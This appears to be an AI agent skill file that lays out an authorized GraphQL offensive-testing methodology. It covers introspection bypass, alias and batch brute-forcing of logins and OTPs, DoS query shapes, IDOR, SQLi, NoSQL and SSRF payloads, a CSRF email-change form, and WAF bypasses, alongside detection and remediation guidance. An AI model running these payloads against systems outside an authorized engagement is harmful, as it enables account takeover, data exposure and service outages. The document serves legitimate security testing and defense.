---
name: godmode-graphql
description: "GraphQL offensive testing for authorized web/API engagements: introspection enumeration and bypass (field-suggestion leakage / Clairvoyance schema recovery), engine fingerprinting (graphw00f), batching and aliasing attacks to defeat rate limits and brute-force OTP/login, deep-recursion / field-duplication / directive-overloading / fragment-reuse DoS (Apollo 2025 CVE cluster), IDOR and access-control flaws via aliases and nested resolvers, injection (SQLi/NoSQL/SSRF/command) through resolver arguments, GraphQL CSRF, and tooling (graphw00f, Clairvoyance, InQL, BatchQL, GraphQL Cop). Companion arsenal.md and bypasses.md. Load when a target exposes /graphql (or GraphQL over GET/POST/websocket), when you see introspection or suggestion responses, or when testing a GraphQL API's auth, rate limits, or resource limits."
version: "1.2.0"
last_verified: "2026-12-25"
category: web
surface: "GraphQL API"
severity: high
difficulty: intermediate
triggers:
  - "graphql"
  - "graphql security"
  - "introspection"
  - "graphql batching"
  - "graphql aliasing"
  - "graphql dos"
  - "graphw00f"
  - "clairvoyance"
  - "inql"
tags:
  - graphql
  - api
  - introspection
  - dos
  - web
mitre:
  - T1190
  - T1213
cwe:
  - CWE-639
  - CWE-770
  - CWE-200
owasp:
  - "A01:2021"
  - "A01:2025"
  - "API1:2023"
  - "API8:2023"
  - "API4:2023"
  - "WSTG-APIT-01"
capec:
  - CAPEC-54
tools:
  - graphw00f
  - clairvoyance
  - inql
  - batchql
  - graphql-cop
  - burp-suite
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-sqli
  - godmode-ssrf
  - godmode-race-condition
  - godmode-parameter-pollution
authorization: required
sources:
  - title: "OWASP WSTG — Testing GraphQL"
    url: "https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/12-API_Testing/01-Testing_GraphQL/"
    kind: standard
  - title: "PortSwigger — GraphQL API vulnerabilities (Web Security Academy)"
    url: "https://portswigger.net/web-security/graphql"
    kind: docs
  - title: "OWASP Cheat Sheet — GraphQL Security"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html"
    kind: docs
  - title: "graphw00f — GraphQL server engine fingerprinting"
    url: "https://github.com/dolevf/graphw00f"
    kind: tool
  - title: "Clairvoyance — recover GraphQL schema from a service with disabled introspection"
    url: "https://github.com/nikitastupin/clairvoyance"
    kind: tool
  - title: "InQL — Burp Suite GraphQL scanner"
    url: "https://github.com/doyensec/inql"
    kind: tool
  - title: "NVD — CVE-2025-32032 (Apollo Router query-planner DoS via nested reused fragments)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-32032"
    date: "2025"
    kind: cve
  - title: "NVD — CVE-2024-47614 (async-graphql unbounded directives DoS)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-47614"
    date: "2024-10"
    kind: cve
  - title: "Black Hat GraphQL (Nick Aleks, Dolev Farhi; No Starch Press, 2023) — reference"
    url: "https://nostarch.com/black-hat-graphql"
    date: "2023"
    kind: research
  - title: "NVD — CVE-2025-31496 (apollo-compiler validation DoS via deeply nested fragments, fixed 1.27.0)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-31496"
    date: "2025-04"
    kind: cve
  - title: "NVD — CVE-2025-32031 (Apollo Gateway expensive query planning via nested/reused fragments)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-32031"
    date: "2025-04"
    kind: cve
  - title: "NVD — CVE-2025-32380 (Apollo Router Core validation DoS, fixed 1.61.2 / 2.1.1)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-32380"
    date: "2025-04"
    kind: cve
  - title: "GitHub Security Advisory database — Apollo / GraphQL packages"
    url: "https://github.com/advisories?query=graphql"
    kind: advisory
  - title: "PayloadsAllTheThings — GraphQL Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/GraphQL%20Injection"
    kind: research
---

# GraphQL — Offensive Testing Methodology

GraphQL collapses an API into one endpoint and one flexible query language — which also collapses a lot of per-endpoint security assumptions. One request can fan out into thousands of resolver calls (DoS), bundle hundreds of login attempts (rate-limit bypass via batching/aliasing), reach objects the UI never exposes (IDOR via field traversal), and carry injection straight into a resolver's backend query. Introspection hands you the whole schema; even when it's off, field-suggestion errors leak it back.

> **Authorization:** Batching/DoS tests can take a service down and brute-force can lock accounts — only test within a written scope, cap your batch sizes and query depth to a safe demonstration, and prefer read-only proofs. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Locate the endpoint** (`/graphql`, `/api/graphql`, `/graphql/console`, `/v1/graphql`, GraphiQL/Playground; also GET and websocket transports).
2. **Fingerprint the engine** with graphw00f → know Apollo vs Hasura vs graphql-ruby vs async-graphql, each with distinct quirks/defaults.
3. **Recover the schema**: introspection if on; else Clairvoyance via suggestion leakage.
4. **Map the attack surface**: queries, mutations, subscriptions, sensitive fields, object IDs, resolver arguments that reach a backend.
5. **Test the GraphQL-specific classes**: batching/aliasing abuse, DoS (depth/width/directives), IDOR via aliases, injection through args, CSRF.
6. **Prove impact safely** and recommend depth/cost/batch limits + authorization at resolver level.

---

## Reconnaissance & Surface Mapping

```bash
# Find the endpoint + whether introspection is on
curl -s https://target.example/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}'            # {"data":{"__typename":"Query"}} = live GraphQL
# Fingerprint the engine (Apollo/Hasura/graphql-ruby/Yoga/async-graphql/...)
python3 main.py -d -f -t https://target.example/graphql   # graphw00f (dolevf/graphw00f): -d detect path, -f fingerprint
# Common endpoints/consoles to try
# /graphql /graphql/console /graphiql /playground /api/graphql /v1/graphql /subscriptions (ws)
```

Engine fingerprint matters: it predicts default introspection state, suggestion behaviour, batching support, and which DoS/CVE applies.

---

## Detection & Triage

### Introspection (full schema in one shot)

```graphql
query { __schema { types { name fields { name args { name type { name } } } } } }
```

```
# Decision tree
__schema returns types ................ introspection ON -> dump full schema (InQL / graphql-cop)
introspection blocked/empty ........... try suggestion leakage + Clairvoyance
"Did you mean 'users'?" in errors ..... field suggestions ON -> recover schema even with introspection off
GET ?query=... works .................. GraphQL-over-GET -> enables CSRF + cache tricks
array of queries accepted ............. batching ON -> rate-limit/brute-force bypass
array rejected ........................ try alias batching inside one operation (Apollo Server 4+ rejects
                                        HTTP array batching unless allowBatchedHttpRequests is set)
```

### Introspection bypass / schema recovery

- **Suggestion leakage:** GraphQL servers often reply `Did you mean "email"?` to a near-miss field. Clairvoyance walks a wordlist against these to rebuild the schema without introspection.
- **Filter evasion:** where introspection is blocked by a naive regex on `__schema`, try whitespace/newline after `__schema`, or switch transport (GET / `x-www-form-urlencoded` POST) if the filter only inspects JSON POST bodies. Verify against the specific stack; treat these as stack-dependent.

```bash
clairvoyance -o schema.json https://target.example/graphql -w wordlist.txt
```

---

## Exploitation

### Batching & aliasing — defeat per-request rate limits

Aliases let one operation run the *same* field many times under different names; array batching sends many operations in one HTTP request. Either bundles hundreds of attempts into a single request that per-request rate limiters never catch — brute-forcing login, OTP, coupon, or 2FA.

```graphql
# Aliasing: 100 login attempts in ONE request/operation
mutation {
  a1: login(user:"admin", pass:"p1"){ token }
  a2: login(user:"admin", pass:"p2"){ token }
  a3: login(user:"admin", pass:"p3"){ token }
  # ... aN
}
```

```json
// Array batching: many operations, one HTTP request
[ {"query":"mutation{login(user:\"admin\",pass:\"p1\"){token}}"},
  {"query":"mutation{login(user:\"admin\",pass:\"p2\"){token}}"} ]
```

Automate with **BatchQL** / Burp Intruder on the alias index. Pair with `godmode-race-condition`'s single-packet attack when the limit is a true counter race.

### Denial of service — depth, width, directives

```graphql
# Deeply nested / circular relationships explode resolver work
query { posts { author { posts { author { posts { author { id } } } } } } }
```

```graphql
# Field duplication / aliasing width
query { q1: expensiveField q2: expensiveField q3: expensiveField  # ...xN }
```

```graphql
# Directive overloading (see CVE-2024-47614 for unbounded directives)
query { __typename @a @a @a @a @a @a @a @a @a @a @a @a @a @a @a }
```

Keep DoS demonstrations to a **bounded, recoverable** proof (measure response-time growth at small N; do not sustain traffic that takes the service down).

### IDOR / broken access control via aliases & nested resolvers

GraphQL authorization is often enforced per top-level field but *not* on nested resolvers or sibling aliases. Reach another user's object by ID, or pull a protected field through a relation the auth check missed:

```graphql
query { user(id: 1337) { email phone ssn } }            # direct IDOR
query { me { orders { paymentMethod { cardNumber } } } } # over-fetch via relation
query { a: user(id:1){email} b: user(id:2){email} }      # alias to enumerate
```

### Injection through resolver arguments

Arguments flow into backend queries — treat them as normal injection sinks:

```graphql
query { users(filter: "' OR 1=1-- -") { id } }          # SQLi -> godmode-sqli
query { product(id: "{$gt:''}") { name } }              # NoSQL
query { fetchUrl(url: "http://169.254.169.254/latest/meta-data/") { body } } # SSRF -> godmode-ssrf
```

### GraphQL CSRF

If the endpoint accepts a "simple" content type (`application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`) or GET and relies on cookies without a CSRF token, a cross-site form/`fetch` can run mutations as the victim. Apollo's CSRF prevention only treats `application/json` or a non-empty `Apollo-Require-Preflight`/`X-Apollo-Operation-Name` header as safe. The GraphQL-over-HTTP draft says GET MUST NOT execute mutations, so a working GET mutation is itself a finding; GET *queries* mostly matter as XS-Search side channels (`godmode-xs-leaks`).

```html
<form action="https://target.example/graphql" method="POST">
  <input name="query" value="mutation{changeEmail(email:&quot;a@evil.tld&quot;){ok}}">
</form><script>document.forms[0].submit()</script>
```

---

## Payload Arsenal

Curated high-signal set below; the **exhaustive** probes (full introspection query, suggestion-leakage words, batching/aliasing templates, every DoS shape, injection vectors, CSRF variants) are in [`arsenal.md`](arsenal.md). Cap DoS/brute-force at a safe demonstration N.

### Confirm + fingerprint + schema

```bash
curl -s https://t.example/graphql -H 'Content-Type: application/json' -d '{"query":"{__typename}"}'
python3 main.py -d -f -t https://t.example/graphql                      # engine (Apollo/Hasura/Yoga/...)
# full introspection:
curl -s https://t.example/graphql -H 'Content-Type: application/json' \
 -d '{"query":"query{__schema{queryType{name}types{name kind fields{name args{name}}}}}"}'
clairvoyance -o schema.json https://t.example/graphql -w words.txt  # when introspection is off
```

### Batching & aliasing (one HTTP request = hundreds of attempts)

```graphql
mutation { a1:login(user:"admin",pass:"p1"){token} a2:login(user:"admin",pass:"p2"){token} }
```
```json
[ {"query":"mutation{login(user:\"admin\",pass:\"p1\"){token}}"},
  {"query":"mutation{login(user:\"admin\",pass:\"p2\"){token}}"} ]
```

### DoS shapes (measure the response-time curve at small N; never sustain an outage)

```graphql
# deep nesting / circular relations
query { posts{author{posts{author{posts{author{id}}}}}} }
# alias/field width
query { a:expensiveField b:expensiveField c:expensiveField }
# directive overloading (CVE-2024-47614 class)
query { __typename @a @a @a @a @a @a @a @a @a @a }
# reused named fragments — expensive query planning (Apollo 2025 CVE cluster)
query { ...f ...f ...f } fragment f on Query { a:__typename b:__typename }
```

### IDOR + injection through args

```graphql
query { user(id:1337){email phone ssn} }                                   # direct IDOR
query { node(id:"T3JkZXI6MTAwMg=="){ ...on Order {total} } }               # global-id IDOR
query { users(filter:"' OR 1=1-- -"){id} }                                 # SQLi -> godmode-sqli
query { product(id:"{\"$gt\":\"\"}"){name} }                                # NoSQL
query { fetchUrl(url:"http://169.254.169.254/latest/meta-data/"){body} }   # SSRF -> godmode-ssrf
```

---

## Bypass Playbook

Introspection filters, auth, and rate limits all have GraphQL-specific bypasses; the full set is in [`bypasses.md`](bypasses.md).

```text
introspection blocked  -> whitespace/newline/comma after __schema ; GET/form-encoded transport ;
                          aliased __schema ; suggestion-leakage + Clairvoyance ; .graphql well-known
rate limit per-request -> aliasing + array batching multiply attempts in one request
per-field authz        -> reach the field via a relation/nested resolver or node() the check missed
WAF on arg payloads    -> split signature across aliases ; variables instead of inline literals ;
                          transport switch ; see godmode-waf-bypass / godmode-parameter-pollution
persisted-queries only -> APQ is a cache, not an allow-list: send the full query + its sha256 hash once to register it
```

---

## Current Techniques & Recent CVEs

Verify versions against the vendor advisory before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-04 | **CVE-2025-32032** — query-planner DoS via deeply nested, reused named fragments (CWE-770) | Apollo Router < 1.61.2 and 2.0.0–2.1.0 | Fixed 1.61.2 / 2.1.1; GHSA-94hh-jmq8-2fgp |
| 2025-04 | **CVE-2025-32031** — expensive query planning via nested/reused fragments; pre-2.10.1 optimizations frequently bypassed | Apollo Gateway / Query Planner | NVD; part of the April-2025 Apollo cluster |
| 2025-04 | **CVE-2025-31496** — validation DoS from deeply nested fragments | apollo-compiler < 1.27.0 | Fixed 1.27.0 |
| 2025-04 | **CVE-2025-32380** — validation DoS (apollo-compiler re-validating deeply nested, reused named fragments) | Apollo Router Core < 1.61.2 and 2.0.0-alpha.0 to < 2.1.1 | cvelistV5; sibling of CVE-2025-32032 |
| 2024-10 | **CVE-2024-47614** — unbounded directives per field DoS (CWE-770) | async-graphql (Rust) < 7.0.10 | Fix: upgrade or `limit_directives`; GHSA-5gc2-7c65-8fq8 |
| ongoing | **Batching/aliasing rate-limit bypass** for login/OTP brute force | any engine allowing batching/aliases | hundreds of attempts per HTTP request |
| ongoing | **Suggestion-leakage schema recovery** when introspection is disabled | engines with field suggestions on | Clairvoyance |

### Tooling

```bash
python3 main.py -d -f -t https://target.example/graphql     # engine fingerprint
clairvoyance -o schema.json https://target.example/graphql -w words.txt  # recover schema
# InQL v6 (Burp): Scanner auto-generates operations + Points-of-Interest; Schema Bruteforcer (Clairvoyance-based) or "Extract Schema from History" when introspection is off; Batch Queries tab for alias/array batching
python3 graphql-cop.py -t https://target.example/graphql -o json  # quick audit: batching/introspection/suggestions/DoS
# BatchQL: batching & CSRF checks
```

---

## WAF / Filter / Defense Bypass

- **Transport switching:** if a filter only inspects JSON POST, try GET (`?query=`) or form-encoded POST.
- **Introspection filter evasion:** whitespace/newline/comma after `__schema`; aliasing reserved fields.
- **Aliasing to fragment a signature** across sibling fields; move inline literals into `variables`; combine with `godmode-parameter-pollution` / `godmode-waf-bypass` when args carry injection payloads a WAF blocks.
- Full set (introspection-filter, auth, rate-limit, WAF, persisted-query bypasses) in the **Bypass Playbook** above and [`bypasses.md`](bypasses.md).

## Proving Impact (Safe PoC)

- **Schema recovery:** show the recovered schema (type/field names) — not customer data — as evidence introspection/suggestions leak.
- **Batching:** demonstrate N attempts in one request bypassing the rate limiter with a *small* N and benign credentials; don't actually brute-force a real account to lockout.
- **DoS:** report the response-time curve as query depth/width grows at modest values; never sustain a full outage.
- **IDOR:** retrieve one benign field of a test/second account you control to prove cross-object access, then stop.

## Detection / Defender View

- **In logs:** single requests with huge query depth or hundreds of aliases/operations; arrays of operations (batching); repeated near-miss field names (suggestion-probing / Clairvoyance); `__schema`/`__type` queries; mutations arriving via GET or form-encoded POST (CSRF).
- **Telemetry/queries:** alert on query cost/complexity over a threshold, on alias/operation count per request, on introspection queries in production, and on resolver-level authorization failures spiking.
- **Hunt:** one HTTP request causing a disproportionate number of DB/backend calls; login mutations with many aliases; schema-shaped probing bursts.

## Remediation

- **Disable introspection and field suggestions in production** (defense in depth, not a boundary on its own).
- **Enforce query cost/complexity + depth limits** and **cap batch size / alias count / operations per request**; reject beyond the budget.
- **Rate-limit by operation**, not just by HTTP request (so batching/aliasing can't multiply attempts).
- **Authorize at the resolver/field level** — every nested resolver re-checks access; never assume the top-level field guard suffices (object-level auth for IDs).
- **Treat all arguments as untrusted** — parameterized backend queries, allowlist SSRF-able URLs, validate/escape (`godmode-sqli`, `godmode-ssrf`).
- **Require a CSRF token / disallow GET+form-encoded** for state-changing operations; use a persisted-queries allowlist where possible.

## Engagement Cheatsheet

```bash
# 1. confirm + fingerprint
curl -s https://target.example/graphql -d '{"query":"{__typename}"}' -H 'Content-Type: application/json'
python3 main.py -d -f -t https://target.example/graphql
# 2. schema: introspection {__schema{types{name}}} ; else clairvoyance
# 3. batching/aliasing -> rate-limit bypass (BatchQL / aliased mutations)
# 4. DoS curve: nested/duplicated/directive-heavy query at small N
# 5. IDOR: user(id:<other>) ; injection: filter/url args -> sqli/ssrf
# 6. report: disable introspection, cost+depth+batch limits, resolver-level authz
```

## Pitfalls & OPSEC

- DoS and brute-force are **genuinely disruptive** — keep N small, time windows short, and coordinate with the client.
- Introspection "off" is not "safe" — always try suggestion leakage before concluding the schema is hidden.
- Some engines **persist queries** (allowlist) — arbitrary queries are rejected; look for the persisted-query API instead.
- Batching support varies by engine/config — if arrays are rejected, pivot to aliasing.
- Error verbosity differs; a hardened server returns generic errors and no suggestions — note the stronger posture rather than forcing a false positive.
- Subscriptions (websocket) are an often-forgotten surface with their own auth gaps.

## Key References

- CWE-639 (authorization bypass via user-controlled key / IDOR), CWE-770 (resource allocation without limits), CWE-200 (information exposure); OWASP A01:2025, API1:2023, API8:2023, API4:2023; WSTG-APIT-01 (v4.2); CAPEC-54; ATT&CK T1190, T1213.
- OWASP WSTG — Testing GraphQL — https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — GraphQL API vulnerabilities — https://portswigger.net/web-security/graphql
- OWASP GraphQL Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html
- graphw00f — https://github.com/dolevf/graphw00f · Clairvoyance — https://github.com/nikitastupin/clairvoyance · InQL — https://github.com/doyensec/inql
- CVE-2025-32032 (Apollo Router) — https://nvd.nist.gov/vuln/detail/CVE-2025-32032 · CVE-2024-47614 (async-graphql) — https://nvd.nist.gov/vuln/detail/CVE-2024-47614
